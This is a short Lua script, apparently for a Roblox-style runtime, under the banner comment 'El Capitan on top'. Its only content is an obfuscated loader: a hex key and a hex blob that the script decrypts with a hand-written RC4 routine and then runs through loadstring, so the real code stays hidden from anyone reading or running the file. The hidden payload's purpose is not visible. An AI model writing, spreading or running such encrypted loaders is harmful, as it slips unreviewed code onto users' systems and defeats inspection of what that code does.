--[[ ⚓ El Capitan on top ]]
local k="d37de9fc2cc35cc8a3facdd87352f4b321afac1b7a13942df53af016dcd98b5f"
local d="bfe2eadb7dc09c5872443bccd0800e57069cf3ff7f4f147b9a99fd57184d9e3f5876db2bcee98e27d7dd37a7e8d369dd060de848c0c87305b4163b7bee8ca9534f17e5e93e98505c61c0e9ed67a88cdf69c7c2bf3024c746e0b7690fc3e3a6cfa1eb1b29a8c895cd314b5827062320456bededf656209540de986a32e4cae8554c3f514e6416173dc30be74597b1d340f2c843fbbd94cd599a661abb8510f13b550d2c9b6d9893c1b9a09bf052a7a3b377dbeb4cbd34b8207e2ee6283b9412aaef32615749c4bfed198285f3431730947abbb71b20a6486ac0372d008cdda74b31e38bf7dc1246a00a991c13591baa86b733b7c77a6938906e69925330230dd2f7bd6840e097b2bd19b981d2c0c77c64dab48a183665dadcedcca36df18aaca3c21b"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
